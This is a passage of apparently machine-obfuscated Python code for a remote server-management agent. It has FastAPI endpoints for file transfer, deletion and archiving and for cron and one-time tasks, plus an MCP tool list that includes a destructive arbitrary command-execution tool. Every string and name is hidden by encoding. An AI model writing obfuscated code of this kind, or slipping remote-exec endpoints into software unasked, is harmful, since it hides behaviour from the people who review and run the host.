    return FileUploadRawResponse(status=codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), completed=False, message=O0_var_2106.get(codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'), codecs.decode('\\u0055\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e\\u0020\\u0075\\u0070\\u006c\\u006f\\u0061\\u0064\\u0020\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape')))

@app.post(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065\\u002f\\u0064\\u006f\\u0077\\u006e\\u006c\\u006f\\u0061\\u0064', 'unicode_escape'))
async def O0_fn_87(request: Request, body: FileDownloadRequest=Body(...)):
    if not body.path:
        return JSONResponse(400, {codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u0070\\u0061\\u0074\\u0068\\u0020\\u0072\\u0065\\u0071\\u0075\\u0069\\u0072\\u0065\\u0064', 'unicode_escape')})
    O0_var_2107 = request.app.state.file_manager
    O0_var_2108, O0_var_2109, O0_var_2110 = O0_var_2107.download_file(body.path)
    if not Config.DEBUG and request.headers.get(codecs.decode('\\u0078\\u002d\\u0064\\u006c\\u002d\\u0065\\u006e\\u0063', 'unicode_escape')) == codecs.decode('\\u0031', 'unicode_escape') and (0 < Config.DOWNLOAD_ENCRYPT_MAX) and (O0_var_2110 <= Config.DOWNLOAD_ENCRYPT_MAX):
        try:
            O0_var_2111 = CryptoManager.encrypt_data(O0_var_2108.read_bytes(), Config._raw_key)
        except Exception as exc:
            raise HTTPException(status_code=500, detail=codecs.decode('\\u0044\\u006f\\u0077\\u006e\\u006c\\u006f\\u0061\\u0064\\u0020\\u0065\\u006e\\u0063\\u0072\\u0079\\u0070\\u0074\\u0069\\u006f\\u006e\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape')) from exc
        return Response(content=O0_var_2111, media_type=codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u002f\\u006f\\u0063\\u0074\\u0065\\u0074\\u002d\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape'), headers={codecs.decode('\\u0078\\u002d\\u0065\\u006e\\u0063\\u0072\\u0079\\u0070\\u0074\\u0065\\u0064', 'unicode_escape'): codecs.decode('\\u0074\\u0072\\u0075\\u0065', 'unicode_escape'), codecs.decode('\\u0078\\u002d\\u0066\\u0069\\u006c\\u0065\\u002d\\u0073\\u0069\\u007a\\u0065', 'unicode_escape'): str(O0_var_2110), codecs.decode('\\u0078\\u002d\\u006f\\u0072\\u0069\\u0067\\u0069\\u006e\\u0061\\u006c\\u002d\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): str(O0_var_2108.relative_to(Path(Config.FILE_ROOT)))})
    from fastapi.responses import FileResponse
    return FileResponse(path=str(O0_var_2108), filename=O0_var_2108.name, media_type=O0_var_2109, headers={codecs.decode('\\u0078\\u002d\\u0066\\u0069\\u006c\\u0065\\u002d\\u0073\\u0069\\u007a\\u0065', 'unicode_escape'): str(O0_var_2110), codecs.decode('\\u0078\\u002d\\u006f\\u0072\\u0069\\u0067\\u0069\\u006e\\u0061\\u006c\\u002d\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): str(O0_var_2108.relative_to(Path(Config.FILE_ROOT)))})

@app.delete(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065', 'unicode_escape'), response_model=FileDeleteResponse)
async def O0_fn_88(request: Request, body: FileDeleteRequest=Body(...)):
    O0_var_2112 = body.paths
    if not O0_var_2112:
        O0_var_2113 = await request.body()
        O0_var_2114 = json.loads(O0_var_2113.decode()) if O0_var_2113 else {}
        O0_var_2112 = [O0_var_2116 for O0_var_2115 in [codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'), codecs.decode('\\u0070\\u0061\\u0074\\u0068\\u0032', 'unicode_escape'), codecs.decode('\\u0070\\u0031', 'unicode_escape'), codecs.decode('\\u0070\\u0032', 'unicode_escape')] if (O0_var_2116 := O0_var_2114.get(O0_var_2115))]
    if not O0_var_2112:
        return JSONResponse(status_code=400, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0072\\u0065\\u0073\\u0075\\u006c\\u0074\\u0073', 'unicode_escape'): []})
    O0_var_2117 = request.app.state.file_manager
    O0_var_2118 = O0_var_2117.delete_paths(O0_var_2112)
    return O0_var_2118

@app.put(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065', 'unicode_escape'), response_model=FileMoveResponse, response_model_exclude_none=True)
async def O0_fn_89(request: Request, move_map: Dict[str, str]=Body(..., examples={codecs.decode('\\u002f\\u0074\\u006d\\u0070\\u002f\\u006f\\u006c\\u0064\\u002e\\u0074\\u0078\\u0074', 'unicode_escape'): codecs.decode('\\u002f\\u0061\\u0072\\u0063\\u0068\\u0069\\u0076\\u0065\\u002f\\u006f\\u006c\\u0064\\u002e\\u0074\\u0078\\u0074', 'unicode_escape')})):
    O0_var_2119 = request.app.state.file_manager
    O0_var_2120 = O0_var_2119.move_paths(move_map)
    return O0_var_2120

@app.post(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065\\u002f\\u0063\\u0070', 'unicode_escape'), response_model=FileMoveResponse, response_model_exclude_none=True)
async def O0_fn_90(request: Request, copy_map: Dict[str, str]=Body(..., description=codecs.decode('\\u6e90\\u8def\\u5f84\\u5230\\u76ee\\u6807\\u8def\\u5f84\\u7684\\u6620\\u5c04', 'unicode_escape'), examples=[{codecs.decode('\\u002f\\u0074\\u006d\\u0070\\u002f\\u006f\\u006c\\u0064\\u002e\\u0074\\u0078\\u0074', 'unicode_escape'): codecs.decode('\\u002f\\u0061\\u0072\\u0063\\u0068\\u0069\\u0076\\u0065\\u002f\\u006f\\u006c\\u0064\\u002e\\u0074\\u0078\\u0074', 'unicode_escape'), codecs.decode('\\u002f\\u0074\\u006d\\u0070\\u002f\\u006c\\u006f\\u0067\\u0073', 'unicode_escape'): codecs.decode('\\u002f\\u0062\\u0061\\u0063\\u006b\\u0075\\u0070\\u002f\\u006c\\u006f\\u0067\\u0073', 'unicode_escape')}])):
    O0_var_2121 = request.app.state.file_manager
    O0_var_2122 = O0_var_2121.copy_paths(copy_map)
    return O0_var_2122

@app.post(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065\\u002f\\u006e\\u0065\\u0077', 'unicode_escape'), response_model=FileMkdirResponse)
async def O0_fn_91(request: Request, body: FileMkdirRequest=Body(...)):
    if not body.path:
        return JSONResponse(status_code=400, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0070\\u0061\\u0074\\u0068\\u0020\\u0072\\u0065\\u0071\\u0075\\u0069\\u0072\\u0065\\u0064', 'unicode_escape'), codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): codecs.decode('', 'unicode_escape')})
    O0_var_2123 = request.app.state.file_manager
    O0_var_2124 = O0_var_2123.create_directory(body.path)
    return O0_var_2124

@app.post(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065\\u002f\\u007a\\u0069\\u0070', 'unicode_escape'), response_model=FileZipResponse, response_model_exclude_none=True)
async def O0_fn_92(request: Request, body: FileZipRequest=Body(...)):
    if not body.path:
        return JSONResponse(status_code=400, content={codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u0070\\u0061\\u0074\\u0068\\u0020\\u0072\\u0065\\u0071\\u0075\\u0069\\u0072\\u0065\\u0064', 'unicode_escape')})
    if not body.items or not isinstance(body.items, list):
        return JSONResponse(status_code=400, content={codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u0069\\u0074\\u0065\\u006d\\u0073\\u0020\\u0072\\u0065\\u0071\\u0075\\u0069\\u0072\\u0065\\u0064\\u0020\\u0028\\u006e\\u006f\\u006e\\u002d\\u0065\\u006d\\u0070\\u0074\\u0079\\u0020\\u0061\\u0072\\u0072\\u0061\\u0079\\u0029', 'unicode_escape')})
    O0_var_2125 = request.app.state.file_manager
    O0_var_2126 = O0_var_2125.zip_items(body.path, body.items, flat=bool(body.flat))
    return O0_var_2126

@app.post(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065\\u002f\\u0075\\u006e\\u007a\\u0069\\u0070', 'unicode_escape'), response_model=FileUnzipResponse)
async def O0_fn_93(request: Request, body: FileUnzipRequest=Body(...)):
    if not body.path:
        return JSONResponse(status_code=400, content={codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u0070\\u0061\\u0074\\u0068\\u0020\\u0072\\u0065\\u0071\\u0075\\u0069\\u0072\\u0065\\u0064', 'unicode_escape')})
    O0_var_2127 = request.app.state.file_manager
    O0_var_2128 = O0_var_2127.unzip_archive(body.path, dest_path=body.dest_path, overwrite=bool(body.overwrite), entries=body.entries)
    return O0_var_2128

@app.get(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u006f\\u006e\\u0065\\u0074\\u0069\\u006d\\u0065', 'unicode_escape'), response_model=OneTimeTaskGetResponse)
async def O0_fn_94(request: Request):
    O0_var_2129 = request.app.state.task_manager.get_onetime_tasks()
    return O0_var_2129

@app.post(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u006f\\u006e\\u0065\\u0074\\u0069\\u006d\\u0065', 'unicode_escape'), response_model=OneTimeTaskResponse)
async def O0_fn_95(request: Request, tasks: List[str]=Body(default=[])):
    return await asyncio.to_thread(request.app.state.task_manager.set_onetime_tasks, tasks)

@app.get(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u0063\\u0072\\u006f\\u006e', 'unicode_escape'), response_model=CronTasksResponse)
async def O0_fn_96(request: Request):
    O0_var_2130 = request.app.state.task_manager.get_cron_tasks()
    return O0_var_2130

@app.post(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u0063\\u0072\\u006f\\u006e', 'unicode_escape'), response_model=CronTasksResponse)
async def O0_fn_97(request: Request, tasks: Dict[str, str]=Body(default={}, examples=[{codecs.decode('\\u002a\\u002f\\u0031\\u0030\\u0020\\u002a\\u0020\\u002a\\u0020\\u002a\\u0020\\u002a', 'unicode_escape'): codecs.decode('\\u0070\\u0079\\u0074\\u0068\\u006f\\u006e\\u0020\\u002f\\u006f\\u0070\\u0074\\u002f\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0073\\u002f\\u0068\\u0065\\u0061\\u006c\\u0074\\u0068\\u005f\\u0063\\u0068\\u0065\\u0063\\u006b\\u002e\\u0070\\u0079', 'unicode_escape'), codecs.decode('\\u0030\\u0020\\u0030\\u0020\\u002a\\u0020\\u002a\\u0020\\u0030', 'unicode_escape'): codecs.decode('\\u002f\\u006f\\u0070\\u0074\\u002f\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0073\\u002f\\u0077\\u0065\\u0065\\u006b\\u006c\\u0079\\u005f\\u0072\\u0065\\u0070\\u006f\\u0072\\u0074\\u002e\\u0073\\u0068', 'unicode_escape')}])):
    O0_var_2131 = request.app.state.task_manager.set_cron_tasks(tasks)
    return O0_var_2131

@app.get(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), response_model=TaskStatusResponse)
async def O0_fn_98(request: Request):
    return request.app.state.task_manager.get_status()

@app.post(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u006f\\u006e\\u0065\\u0074\\u0069\\u006d\\u0065\\u002f\\u0065\\u0078\\u0065\\u0063\\u0075\\u0074\\u0065', 'unicode_escape'), response_model=OnetimeExecuteResponse)
async def O0_fn_99(request: Request):
    if not Config.onetasks:
        return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): codecs.decode('\\u004e\\u006f\\u0020\\u0074\\u0061\\u0073\\u006b\\u0073\\u0020\\u0074\\u006f\\u0020\\u0065\\u0078\\u0065\\u0063\\u0075\\u0074\\u0065', 'unicode_escape'), codecs.decode('\\u0065\\u0078\\u0065\\u0063\\u0075\\u0074\\u0065\\u0064', 'unicode_escape'): 0, codecs.decode('\\u0072\\u0065\\u0073\\u0075\\u006c\\u0074\\u0073', 'unicode_escape'): []}
    O0_var_2132 = await asyncio.to_thread(request.app.state.task_manager.run_onetime_tasks)
    return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0065\\u0078\\u0065\\u0063\\u0075\\u0074\\u0065\\u0064', 'unicode_escape'): len(O0_var_2132), codecs.decode('\\u0072\\u0065\\u0073\\u0075\\u006c\\u0074\\u0073', 'unicode_escape'): O0_var_2132}

@app.get(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u006c\\u006f\\u0067\\u002f\\u006f\\u006e\\u0065\\u0074\\u0069\\u006d\\u0065', 'unicode_escape'), response_model=TaskLogResponse)
async def O0_fn_100(request: Request, limit: int=Query(100, ge=1, le=100)):
    O0_var_2133 = request.app.state.task_manager.get_onetime_log(limit)
    return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u0075\\u006e\\u0074', 'unicode_escape'): len(O0_var_2133), codecs.decode('\\u006c\\u006f\\u0067\\u0073', 'unicode_escape'): list(O0_var_2133)}

@app.get(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u006c\\u006f\\u0067\\u002f\\u0063\\u0072\\u006f\\u006e', 'unicode_escape'), response_model=TaskLogResponse)
async def O0_fn_101(request: Request, limit: int=Query(100, ge=1, le=100)):
    O0_var_2134 = request.app.state.task_manager.get_cron_log(limit)
    return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u0075\\u006e\\u0074', 'unicode_escape'): len(O0_var_2134), codecs.decode('\\u006c\\u006f\\u0067\\u0073', 'unicode_escape'): list(O0_var_2134)}

@app.delete(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u006c\\u006f\\u0067\\u002f\\u006f\\u006e\\u0065\\u0074\\u0069\\u006d\\u0065', 'unicode_escape'), response_model=LogClearResponse)
async def O0_fn_102(request: Request):
    return request.app.state.task_manager.clear_logs(codecs.decode('\\u006f\\u006e\\u0065\\u0074\\u0069\\u006d\\u0065', 'unicode_escape'))

@app.delete(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u006c\\u006f\\u0067\\u002f\\u0063\\u0072\\u006f\\u006e', 'unicode_escape'), response_model=LogClearResponse)
async def O0_fn_103(request: Request):
    return request.app.state.task_manager.clear_logs(codecs.decode('\\u0063\\u0072\\u006f\\u006e', 'unicode_escape'))

@app.get(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0074\\u0061\\u0073\\u006b\\u002f\\u006c\\u006f\\u0067\\u002f\\u0073\\u0075\\u006d\\u006d\\u0061\\u0072\\u0079', 'unicode_escape'), response_model=LogSummaryResponse)
async def O0_fn_104(request: Request):

    def O0_fn_105(O0_var_2135):
        O0_var_2136 = list(O0_var_2135)[-10:]
        return {codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c\\u005f\\u006c\\u006f\\u0067\\u0067\\u0065\\u0064', 'unicode_escape'): len(O0_var_2135), codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0063\\u0061\\u0070\\u0061\\u0063\\u0069\\u0074\\u0079', 'unicode_escape'): Config.MAX_TASK_LOG_SIZE, codecs.decode('\\u0072\\u0065\\u0063\\u0065\\u006e\\u0074\\u005f\\u0073\\u0075\\u0063\\u0063\\u0065\\u0073\\u0073', 'unicode_escape'): sum((1 for O0_var_2137 in O0_var_2136 if O0_var_2137.get(codecs.decode('\\u0065\\u0078\\u0069\\u0074\\u0063\\u006f\\u0064\\u0065', 'unicode_escape')) == 0)), codecs.decode('\\u0072\\u0065\\u0063\\u0065\\u006e\\u0074\\u005f\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape'): sum((1 for O0_var_2138 in O0_var_2136 if O0_var_2138.get(codecs.decode('\\u0065\\u0078\\u0069\\u0074\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'), -1) != 0))}
    return {codecs.decode('\\u006f\\u006e\\u0065\\u0074\\u0069\\u006d\\u0065', 'unicode_escape'): O0_fn_105(Config.onetimetasks_log), codecs.decode('\\u0063\\u0072\\u006f\\u006e', 'unicode_escape'): O0_fn_105(Config.crontasks_log)}
MCP_PROTOCOL_VERSIONS = (codecs.decode('\\u0032\\u0030\\u0032\\u0036\\u002d\\u0030\\u0037\\u002d\\u0032\\u0038', 'unicode_escape'), codecs.decode('\\u0032\\u0030\\u0032\\u0035\\u002d\\u0031\\u0031\\u002d\\u0032\\u0035', 'unicode_escape'))
MCP_MODERN_VERSION = codecs.decode('\\u0032\\u0030\\u0032\\u0036\\u002d\\u0030\\u0037\\u002d\\u0032\\u0038', 'unicode_escape')
MCP_MAX_REQUEST_BYTES = 8 * 1024 * 1024
MCP_MAX_OUTPUT_BYTES = 1024 * 1024

class _McpInvalidParams(Exception):
    pass

def _mcp_schema(O0_var_2139=None, O0_var_2140=None):
    O0_var_2141 = {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u006f\\u0062\\u006a\\u0065\\u0063\\u0074', 'unicode_escape'), codecs.decode('\\u0070\\u0072\\u006f\\u0070\\u0065\\u0072\\u0074\\u0069\\u0065\\u0073', 'unicode_escape'): O0_var_2139 or {}}
    if O0_var_2140:
        O0_var_2141[codecs.decode('\\u0072\\u0065\\u0071\\u0075\\u0069\\u0072\\u0065\\u0064', 'unicode_escape')] = list(O0_var_2140)
    return O0_var_2141

def _mcp_tool(name, description, O0_var_2142, O0_var_2143, method, path, *, body_mode=None, body_field=None, query_args=(), readonly=False, destructive=False):
    return {codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): name, codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): description, codecs.decode('\\u0069\\u006e\\u0070\\u0075\\u0074\\u0053\\u0063\\u0068\\u0065\\u006d\\u0061', 'unicode_escape'): _mcp_schema(O0_var_2142, O0_var_2143), codecs.decode('\\u0061\\u006e\\u006e\\u006f\\u0074\\u0061\\u0074\\u0069\\u006f\\u006e\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0069\\u0074\\u006c\\u0065', 'unicode_escape'): name, codecs.decode('\\u0072\\u0065\\u0061\\u0064\\u004f\\u006e\\u006c\\u0079\\u0048\\u0069\\u006e\\u0074', 'unicode_escape'): bool(readonly), codecs.decode('\\u0064\\u0065\\u0073\\u0074\\u0072\\u0075\\u0063\\u0074\\u0069\\u0076\\u0065\\u0048\\u0069\\u006e\\u0074', 'unicode_escape'): bool(destructive), codecs.decode('\\u006f\\u0070\\u0065\\u006e\\u0057\\u006f\\u0072\\u006c\\u0064\\u0048\\u0069\\u006e\\u0074', 'unicode_escape'): False}, codecs.decode('\\u005f\\u006d\\u0065\\u0074\\u0068\\u006f\\u0064', 'unicode_escape'): method, codecs.decode('\\u005f\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): path, codecs.decode('\\u005f\\u0062\\u006f\\u0064\\u0079\\u005f\\u006d\\u006f\\u0064\\u0065', 'unicode_escape'): body_mode, codecs.decode('\\u005f\\u0062\\u006f\\u0064\\u0079\\u005f\\u0066\\u0069\\u0065\\u006c\\u0064', 'unicode_escape'): body_field, codecs.decode('\\u005f\\u0071\\u0075\\u0065\\u0072\\u0079\\u005f\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'): tuple(query_args)}
_MCP_TOOLS = [_mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0062\\u0061\\u0073\\u0065\\u0069\\u006e\\u0066\\u006f', 'unicode_escape'), codecs.decode('\\u83b7\\u53d6\\u4ee3\\u7406\\u7aef\\u57fa\\u7840\\u4fe1\\u606f\\u0020\\u0028\\u5df2\\u5265\\u79bb\\u0020\\u0073\\u0065\\u0073\\u0073\\u0069\\u006f\\u006e\\u005f\\u006b\\u0065\\u0079\\u002f\\u006e\\u006f\\u0069\\u0073\\u0065\\u005f\\u006b\\u0065\\u0079\\u0029', 'unicode_escape'), {}, [], codecs.decode('\\u0047\\u0045\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0062\\u0061\\u0073\\u0065\\u0069\\u006e\\u0066\\u006f', 'unicode_escape'), readonly=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), codecs.decode('\\u83b7\\u53d6\\u4ee3\\u7406\\u7aef\\u5b9e\\u65f6\\u76d1\\u63a7\\u72b6\\u6001\\u0020\\u0028\\u0043\\u0050\\u0055\\u002f\\u5185\\u5b58\\u002f\\u78c1\\u76d8\\u002f\\u7f51\\u7edc\\u0029', 'unicode_escape'), {}, [], codecs.decode('\\u0047\\u0045\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), readonly=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0065\\u0078\\u0065\\u0063', 'unicode_escape'), codecs.decode('\\u5728\\u4ee3\\u7406\\u7aef\\u6267\\u884c\\u4e00\\u6761\\u975e\\u4ea4\\u4e92\\u5f0f\\u7cfb\\u7edf\\u547d\\u4ee4\\u0020\\u0028\\u7834\\u574f\\u6027\\u0029', 'unicode_escape'), {codecs.decode('\\u0063\\u006d\\u0064', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u8981\\u6267\\u884c\\u7684\\u547d\\u4ee4', 'unicode_escape')}, codecs.decode('\\u0063\\u0077\\u0064', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u5de5\\u4f5c\\u76ee\\u5f55\\u0020\\u0028\\u53ef\\u9009\\u0029', 'unicode_escape')}, codecs.decode('\\u0065\\u006e\\u0076', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u006f\\u0062\\u006a\\u0065\\u0063\\u0074', 'unicode_escape'), codecs.decode('\\u0061\\u0064\\u0064\\u0069\\u0074\\u0069\\u006f\\u006e\\u0061\\u006c\\u0050\\u0072\\u006f\\u0070\\u0065\\u0072\\u0074\\u0069\\u0065\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape')}, codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u989d\\u5916\\u73af\\u5883\\u53d8\\u91cf\\u0020\\u0028\\u53ef\\u9009\\u0029', 'unicode_escape')}}, [codecs.decode('\\u0063\\u006d\\u0064', 'unicode_escape')], codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0065\\u0078\\u0065\\u0063', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), destructive=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0066\\u0069\\u006c\\u0065\\u005f\\u006c\\u0069\\u0073\\u0074', 'unicode_escape'), codecs.decode('\\u5217\\u51fa\\u8fdc\\u7a0b\\u76ee\\u5f55\\u6587\\u4ef6', 'unicode_escape'), {codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u76ee\\u5f55\\u8def\\u5f84', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0066\\u0061\\u0075\\u006c\\u0074', 'unicode_escape'): codecs.decode('\\u002e', 'unicode_escape')}, codecs.decode('\\u0072\\u0065\\u0063\\u0075\\u0072\\u0073\\u0069\\u0076\\u0065', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0062\\u006f\\u006f\\u006c\\u0065\\u0061\\u006e', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u662f\\u5426\\u9012\\u5f52', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0066\\u0061\\u0075\\u006c\\u0074', 'unicode_escape'): False}}, [], codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065\\u002f\\u006c\\u0069\\u0073\\u0074', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), readonly=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0066\\u0069\\u006c\\u0065\\u005f\\u0063\\u0061\\u0074', 'unicode_escape'), codecs.decode('\\u67e5\\u770b\\u8fdc\\u7a0b\\u6587\\u672c\\u6587\\u4ef6\\u5185\\u5bb9', 'unicode_escape'), {codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0073\\u0063\\u0072\\u0069\\u0070\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u6587\\u4ef6\\u8def\\u5f84', 'unicode_escape')}}, [codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape')], codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065\\u002f\\u0063\\u0061\\u0074', 'unicode_escape'), body_mode=codecs.decode('\\u0061\\u0072\\u0067\\u0073', 'unicode_escape'), readonly=True), _mcp_tool(codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u005f\\u0066\\u0069\\u006c\\u0065\\u005f\\u0061\\u0075\\u0074\\u0068\\u006f\\u0072\\u0069\\u0074\\u0079\\u005f\\u0067\\u0065\\u0074', 'unicode_escape'), codecs.decode('\\u67e5\\u8be2\\u8fdc\\u7a0b\\u8def\\u5f84\\u6743\\u9650', 'unicode_escape'), {codecs.decode('\\u0070\\u0061\\u0074\\u0068\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0061\\u0072\\u0072\\u0061\\u0079', 'unicode_escape'), codecs.decode('\\u0069\\u0074\\u0065\\u006d\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): 